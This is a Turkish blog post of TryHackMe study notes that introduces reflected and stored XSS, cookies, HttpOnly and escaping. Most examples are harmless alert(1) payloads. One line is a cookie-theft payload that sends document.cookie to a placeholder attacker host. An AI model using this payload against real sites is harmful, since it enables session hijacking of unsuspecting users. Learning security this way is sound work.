---
no: 13
title: "XSS'e Giriş: Reflected ve Stored XSS"
summary: "XSS'i anlamak için önce bilmem gerekenler (DOM, cookie, escaping), payload'ların nereye girdiği ve reflected/stored farkı. TryHackMe notlarım."
series: XSS
part: 1
tags: [xss, tryhackme, reflected xss, stored xss, cookie]
---

[Cupid's Matchmaker](/tr/posts/cupids-matchmaker/)'da stored XSS ile cookie çalmıştım. Şimdi bir adım geri gidip işin temeline bakıyorum. Bu notları TryHackMe'nin [XSS Introduction](https://tryhackme.com/room/xssintroduction) odasını çalışırken aldım.

## Önce bilmem gerekenler

### DOM

DOM (Document Object Model), sayfanın tarayıcının belleğindeki hali. HTML bir kere yükleniyor ve ondan bir element ağacı oluşuyor. Sonraki değişikliklerde JavaScript bu ağaçtaki ilgili elementi bulup güncelliyor.

Aklımda şöyle kaldı: **DOM sunucuda değil, kullanıcının tarayıcısında yaşıyor.** Mesela `fetch` veriyi sunucudan getiriyor, JavaScript de o veriyi ağaçtaki elementlere yerleştiriyor.

### URL parametreleri

URL'de soru işaretinden sonra gelen kısım. Burada `q` parametresinin değeri `hello`:

```
https://example.com/search?q=hello
```

### JavaScript

Tarayıcının içinde çalışan dil. XSS payload'ları da çoğunlukla küçük JavaScript parçaları. JavaScript ile şunlar yapılabiliyor:

- DOM'u okumak ve değiştirmek
- Ağ istekleri göndermek
- Cookie'lere erişmek

XSS'i tehlikeli yapan da bu: Siteye kendi script'imi sokabilirsem bunların hepsini ben de yapabilirim.

### Cookie'ler ve HttpOnly

Cookie'ler session ID ve tercihler gibi küçük bilgileri tutuyor. Session cookie'si JavaScript ile okunabiliyorsa çalınabilir. Buna session hijacking deniyor: Saldırgan admin'in ya da başka bir kullanıcının yerine geçiyor.

`HttpOnly` bayrağı cookie'nin JavaScript ile okunmasını engelliyor. Ama XSS'i engellemiyor: Script yine çalışıyor, sadece o cookie'yi göremiyor.

### Escaping

Özel karakterleri, tarayıcının kod olarak değil düz yazı olarak göreceği hale çevirmek. Mesela `<` yerine `&lt;` yazılıyor:

```html
<!-- Escape edilmemiş: çalışır -->
<script>alert(1)</script>

<!-- Escape edilmiş: ekranda sadece yazı olarak görünür -->
&lt;script&gt;alert(1)&lt;/script&gt;
```

Yani escaping savunma tarafının işi. Saldırgan da bunun eksik ya da yanlış yapıldığı yeri arıyor.

## Payload nereye giriyor?

Kısaca, kullanıcıdan girdi alıp ekranda gösteren her yere:

- Arama kutuları
- Yorum alanları
- Profil isimleri
- Geri bildirim formları
- URL parametreleri

İlk deneme genelde `alert()` oluyor:

```html
<script>alert(1)</script>
```

Kutucuk çıkarsa kodum çalışıyor demektir, başka script'leri denemeye ondan sonra geçiliyor.

## Reflected XSS

Site girdiyi query string, form alanı ya da header gibi bir yerden alıyor ve hiçbir kontrol yapmadan aynı cevapta ekrana basıyor:

```
https://example.com/search?q=<script>alert(1)</script>
```

Girdi kaydedilmediği için kurbanın o isteği kendisinin yapması gerekiyor. Bu da genelde hazırlanmış bir linke tıklatarak oluyor.

Her site girdiyi farklı temizliyor. O yüzden tek bir sihirli payload yok; filtreye ve girdinin sayfada nereye düştüğüne göre payload değişiyor. Filter bypass denen şey de bu.

### Peki cookie nasıl çalınıyor?

Script kurbanın tarayıcısında, o sitenin içinde çalışıyor. Yani kurbanın cookie'sini okuyup saldırganın sunucusuna yollayabiliyor. Cupid's Matchmaker'da kullandığım payload tam olarak buydu:

```html
<script>fetch('http://SALDIRGAN_IP:8000/?c='+document.cookie)</script>
```

Cookie `HttpOnly` ise bu yöntemle okunamıyor.

## Stored XSS

Burada payload sunucuya **kaydediliyor**, ama yine kurbanın tarayıcısında **çalışıyor**. Yorum örneğiyle:

1. Yoruma bir XSS payload'ı yazıyorum.
2. Site bunu olduğu gibi kaydediyor.
3. Escape etmeden yayınlıyor, yorumum sayfanın HTML'inde gerçek bir script'e dönüşüyor.
4. Sayfayı kim açarsa script onun tarayıcısında çalışıyor.

XSS mikrop gibi: Nereden girdiği fark etmiyor, kim açıp çalıştırırsa ona bulaşıyor.

## İkisinin farkı

| | Reflected | Stored |
|---|---|---|
| Payload nerede? | İstekte | Sunucuda kayıtlı |
| Kim etkilenir? | O isteği yapan kişi | Sayfayı açan herkes |
| Nerede çalışır? | Kurbanın tarayıcısında | Kurbanın tarayıcısında |

> **Lesson learned**
> XSS'in kökü hep aynı: Site, kullanıcıdan gelen yazıyı kod gibi basıyor. Bir girdi alanı görünce iki şey sormalıyım: Yazdığım şey nerede ekrana basılıyor ve onu kim açıyor?
